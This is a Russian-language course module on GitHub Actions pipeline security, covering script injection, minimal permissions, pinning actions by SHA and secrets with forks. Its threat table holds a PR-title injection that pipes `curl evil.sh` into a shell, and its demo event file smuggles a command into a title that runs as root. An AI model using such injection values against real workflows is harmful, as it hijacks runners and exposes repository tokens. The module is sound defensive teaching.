---
title: "Безопасность конвейера: базовая теория"
lang: ru
track: cicd
kind: module
doc: basics
slug: 14-pipeline-security
part: 3
tags: [ci,security,github-actions,script-injection,oidc,pull-request-target,sha-pinning,least-privilege]
versions: "GitHub Actions, actions/checkout v7.0.1, aws-actions/configure-aws-credentials@v6, actionlint 1.7.12, act 0.2.99"
status: draft
updated: 2026-12-04
---

# Безопасность конвейера: базовая теория

🌐 **Русский** · [English](basics.en.md)

**Уровни:** [обзор](overview.ru.md) · **1. Базовая** · [2. Продвинутая](advanced.ru.md) · [3. Экспертная](expert.ru.md) · [4. Квиз](quiz.ru.md)

Опирается на [06 · Секреты и окружения](../06-secrets-and-environments/basics.ru.md). Workflow проверены actionlint 1.7.12 и запущены локально через act 0.2.99 (`act -P ubuntu-latest=catthehacker/ubuntu:act-latest`). В выводе — строки лога act (`[Workflow/job] | …`): на GitHub лог оформлен иначе, но шаги выполняются те же. Длинные пути сокращены до `…`. Событие PR для act задаётся файлом JSON.

## Модель угроз

| Угроза | Как выглядит | Защита |
|---|---|---|
| Инъекция | заголовок PR `x"; curl evil.sh \| sh; echo "` попадает в `run` | данные через `env` |
| Чужой код с вашими правами | `pull_request_target` собирает код из форка с секретами | не запускать код PR с секретами |
| Подменённый action | автор (или взломщик) переносит тег `v3` на вредный коммит | закрепление по SHA |
| Утечка долгоживущего ключа | ключ облака в секретах, лог или артефакт | OIDC, минимальные права |
| Лишние права | `contents: write` всем jobs | `permissions: {}` + права на job |

## Инъекция в run

`${{ … }}` вычисляется **до** запуска shell и вставляется в текст скрипта. Workflow из обзора с событием, где заголовок PR содержит кавычку и команду:

```json
{"pull_request": {"title": "fix typo\"; echo \"INJECTED: running as $(id -un) in $PWD\"; echo \"", "head": {"ref": "fix"}, "base": {"ref": "main"}}}
```

```console
$ act pull_request -e evil.json
[Greet PR/safe      ]   | Thanks for the PR: fix typo"; echo "INJECTED: running as $(id -un) in $PWD"; echo "
[Greet PR/vulnerable]   | Thanks for the PR: fix typo
[Greet PR/vulnerable]   | INJECTED: running as root in /mnt/…/sec
[Greet PR/vulnerable]   |
[Greet PR/vulnerable] 🏁  Job succeeded
[Greet PR/safe      ] 🏁  Job succeeded
```

- В `vulnerable` кавычка из заголовка закрыла строку `echo`, и команда `echo "INJECTED…"` выполнилась от root на раннере. Вместо `echo` могло быть что угодно: чтение токена из окружения шагов, push в репозиторий, отправка файлов наружу.
- В `safe` значение пришло через переменную окружения `TITLE`: shell получил его как данные, `$(id -un)` не выполнился.

actionlint находит такие места:

```console
$ actionlint .github/workflows/greet.yml
.github/workflows/greet.yml:9:43: "github.event.pull_request.title" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. see https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks for more details [expression]
```

## Минимальные права

```yaml
permissions: {}          # workflow level: nothing by default
jobs:
  test:
    permissions:
      contents: read     # only what this job needs
```

У `GITHUB_TOKEN` есть права по умолчанию (permissive или restricted — настройка репозитория и организации, см. [06 · Секреты и окружения](../06-secrets-and-environments/advanced.ru.md)). Явный `permissions` у workflow заменяет их; права, не названные явно, становятся `none`.

## Закрепление actions по SHA

Тег `actions/checkout@v7` — изменяемая ссылка. Полный SHA коммита — нет:

```console
$ git ls-remote https://github.com/actions/checkout refs/tags/v7.0.1
3d3c42e5aac5ba805825da76410c181273ba90b1	refs/tags/v7.0.1
$ git ls-remote https://github.com/actions/setup-python refs/tags/v7.1.0
6d4fd22b20465ccc0f7354476588e8df7c9ca0e0	refs/tags/v7.1.0
```

```yaml
name: Pinned
on: push
permissions: {}
jobs:
  test:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0 # v7.1.0
        with:
          python-version: "3.13"
      - run: python --version
```

```console
$ act push -W .github/workflows/pinned.yml
[Pinned/test]   ✅  Success - Main actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
[Pinned/test]   ✅  Success - Main actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0
[Pinned/test]   | Python 3.13.18
[Pinned/test] 🏁  Job succeeded
```

- Нужен **полный** SHA (40 символов): короткий не принимается.
- Комментарий `# v7.0.1` — для людей; Dependabot (`package-ecosystem: github-actions`) обновляет и SHA, и комментарий.
- В настройках репозитория или организации можно включить «Require actions to be pinned to a full-length commit SHA» — тогда workflow с тегами не запустятся.

## Секреты и форки

| Событие | Код | `GITHUB_TOKEN` | Секреты |
|---|---|---|---|
| `pull_request` из ветки репозитория | PR | по настройкам | да |
| `pull_request` из форка | PR | только чтение | нет |
| `pull_request_target` | workflow из основной ветки | базового репозитория, с записью | да |

Поэтому `pull_request` — безопасный выбор для проверок PR. В публичных репозиториях первые PR новых участников по умолчанию ждут одобрения на запуск workflow.

## Частые ошибки

- `${{ github.event.*.title }}`, `head_ref`, тексты комментариев прямо в `run`.
- `permissions` не задан — job получает права по умолчанию.
- Actions по тегу или, хуже, по ветке (`@main`).
- `pull_request_target` + checkout кода PR.
- Ключи облака в секретах вместо OIDC.

## Связанные материалы

- [Продвинутая теория](advanced.ru.md): OIDC, `pull_request_target`, persist-credentials
- [06 · Секреты и окружения](../06-secrets-and-environments/basics.ru.md) — секреты и маскирование
- [09 · Quality gates](../09-quality-gates/advanced.ru.md) — Dependabot для actions

## Источники

- [GitHub Docs: Script injections](https://docs.github.com/en/actions/concepts/security/script-injections)
- [GitHub Docs: Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use)
- [GitHub Docs: Managing GitHub Actions settings for a repository](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/enabling-features-for-your-repository/managing-github-actions-settings-for-a-repository)
- [actionlint: untrusted inputs](https://github.com/rhysd/actionlint/blob/main/docs/checks.md#untrusted-inputs)
